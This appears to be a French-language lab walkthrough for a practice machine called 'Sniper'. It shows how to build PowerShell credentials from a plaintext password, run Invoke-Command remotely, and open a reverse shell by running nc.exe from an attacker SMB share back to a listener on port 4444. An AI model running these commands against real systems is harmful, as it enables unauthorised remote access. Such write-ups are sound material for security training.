---
icon: check-to-slot
---

# Pivotement Windows (PowerShell)

### PowerShell

Nous avons lancé PowerShell sur notre machine d'attaque :

```bash
powershell
```

Nous avons récupéré le nom de l'environnement Windows avec la commande `hostname`, et avons constaté que le nom d'hôte était `Sniper`.

```powershell
hostname
```

Ensuite, nous avons créé une variable pour l'utilisateur `Chris` et une autre pour le mot de passe en utilisant `ConvertTo-SecureString` :

```powershell
$user = "Sniper\Chris"
```

```powershell
$password = ConvertTo-SecureString '36mEAhz/B8xQ~2VM' -AsPlainText -Force
```

Puis, nous avons créé un objet `PSCredential` pour pouvoir exécuter des commandes à distance sur la machine cible :

```bash
$cred = New-Object System.Management.Automation.PSCredential($user, $password)
```

**Exécution de commandes à distance :**\
Nous avons utilisé la commande suivante pour exécuter `whoami` à distance et valider l'accès :

```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {whoami}
```

* Cela nous a permis de confirmer que nous étions bien connectés en tant que **Chris**.

<figure><img src="../../.gitbook/assets/{C164E196-15F9-47E9-8181-332E588D62FD}.png" alt=""><figcaption></figcaption></figure>

**Reverse shell :**\
Pour obtenir un accès complet au système, nous avons mis en place un listener sur le port 4444 :

```bash
rlwrap nc -nlvp 4444
```

Ensuite, nous avons exécuté un reverse shell en utilisant `nc.exe` depuis notre serveur SMB :

{% code overflow="wrap" %}
```powershell
Invoke-Command -Credential $cred -ComputerName Sniper -ScriptBlock {\\10.10.14.3\share\nc.exe -e cmd 10.10.14.3 4444}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2491).png" alt="" width="563"><figcaption></figcaption></figure>
